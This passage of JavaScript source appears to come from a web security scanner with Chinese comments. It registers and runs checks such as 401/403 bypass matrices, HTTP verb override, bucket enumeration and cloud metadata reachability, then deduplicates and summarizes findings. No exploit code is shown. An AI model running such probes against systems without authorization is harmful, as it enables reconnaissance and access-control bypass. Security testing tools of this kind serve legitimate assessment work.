  'http-verb': { fn: checkVerbOverride, needsParam: false, destructive: false, desc: 'HTTP 动词/覆盖头矩阵' },
  'bypass-matrix': { fn: checkBypassMatrix, needsParam: false, destructive: false, desc: '401/403 路径与头绕过矩阵' },
  headers2: { fn: auditHeaders2, needsParam: false, destructive: false, desc: '响应头/CSP/Cookie 深度评分' },
  bucket: { fn: enumBuckets, needsParam: false, destructive: false, desc: '对象存储枚举（需 allowExternal）' },
  metadata: { fn: checkMetadata, needsParam: false, destructive: false, desc: '云元数据可达性线索' },
  cdn: { fn: checkCdn, needsParam: false, destructive: false, desc: 'CDN/云厂商指纹' },
}

export async function runCheck(name, ctx, args = {}) {
  const entry = CHECKS[name]
  if (!entry) throw new ProbeError(`未知检查 ${name}，可选：${Object.keys(CHECKS).join(', ')}`, 'UNKNOWN_CHECK')
  const started = Date.now()
  try {
    const result = await entry.fn(ctx, args)
    return { ok: true, elapsedMs: Date.now() - started, ...result }
  } catch (error) {
    return {
      ok: false,
      check: name,
      elapsedMs: Date.now() - started,
      error: error.message,
      code: error.code || 'PROBE_ERROR',
      findings: [],
    }
  }
}

/** 批量：自动补默认 headers 检查，其余按需。 */
export async function runSuite(names, ctx, argsByCheck = {}) {
  const results = []
  for (const name of names) {
    const result = await runCheck(name, ctx, { url: argsByCheck.url, ...(argsByCheck[name] || argsByCheck) })
    results.push(result)
    if (ctx.ledger) {
      await ctx.ledger.log('probe', {
        check: name,
        target: result.url || argsByCheck.url,
        ok: result.ok,
        findings: (result.findings || []).length,
      })
    }
  }
  const findings = results.flatMap((r) => r.findings || [])
  return { results, findings: dedupeFindings(findings) }
}

export function dedupeFindings(findings = []) {
  const map = new Map()
  for (const f of findings) {
    // technique 参与去重：同一个 /admin 的不同绕过手法是不同证据，不能合并成一条。
    const technique = f.evidence?.technique || ''
    const key = `${f.check}|${f.target}|${f.parameter}|${technique}`
    const prev = map.get(key)
    if (!prev) map.set(key, f)
    else if (prev.confidence !== 'confirmed' && f.confidence === 'confirmed') map.set(key, f)
  }
  return [...map.values()]
}

export function summarizeFindings(findings = []) {
  const bySeverity = {}
  for (const f of findings) bySeverity[f.severity] = (bySeverity[f.severity] || 0) + 1
  return {
    total: findings.length,
    bySeverity,
    checks: unique(findings.map((f) => f.check)),
    digest: sha256(JSON.stringify(findings.map((f) => f.id).sort())).slice(0, 16),
  }
}